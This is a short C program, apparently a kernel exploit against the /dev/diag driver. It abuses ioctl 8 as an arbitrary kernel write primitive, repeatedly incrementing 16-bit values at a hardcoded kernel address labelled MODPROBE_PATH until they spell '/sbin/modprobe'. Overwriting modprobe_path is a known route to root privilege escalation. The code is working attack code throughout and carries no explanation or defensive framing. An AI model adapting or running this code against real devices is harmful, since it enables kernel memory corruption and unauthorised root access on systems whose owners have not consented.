#include <stdio.h>
#include <stdint.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <string.h>
#define MODPROBE_PATH ((unsigned long)0xc0745ca4)
struct diagpkt_delay_params { void *rsp_ptr; int size; int *num_bytes_ptr; };
static int fd;
static int get_current(void){ uint16_t v=0; int nb=0; struct diagpkt_delay_params p={&v,2,&nb}; if(ioctl(fd,8,&p)<0) return -1; return v; }
struct hw { unsigned long addr; uint16_t value; };
static int cmp(const void*a,const void*b){ uint16_t x=((const struct hw*)a)->value,y=((const struct hw*)b)->value; return (x>y)-(x<y); }
int main(void){ fd=open("/dev/diag",O_RDWR); if(fd<0){perror("diag");return 2;}
 const char *s="/sbin/modprobe"; size_t len=strlen(s)+1; int n=(len+1)/2; struct hw w[16];
 for(int i=0;i<n;i++){ uint8_t lo=s[i*2], hi=(i*2+1<len)?s[i*2+1]:0; w[i].addr=MODPROBE_PATH+i*2; w[i].value=lo|(hi<<8);} 
 /* insertion sort by value */
 for(int i=1;i<n;i++){ struct hw k=w[i]; int j=i-1; while(j>=0&&w[j].value>k.value){w[j+1]=w[j];j--;} w[j+1]=k;}
 for(int i=0;i<n;i++){ int cur=get_current(); if(cur<0) return 3; unsigned long cnt=(uint16_t)(w[i].value-(uint16_t)cur); if(!cnt)cnt=65536; for(unsigned long j=0;j<cnt;j++){ int u; struct diagpkt_delay_params p={(void*)w[i].addr,2,&u}; if(ioctl(fd,8,&p)<0) return 4; } }
 close(fd); return 0; }
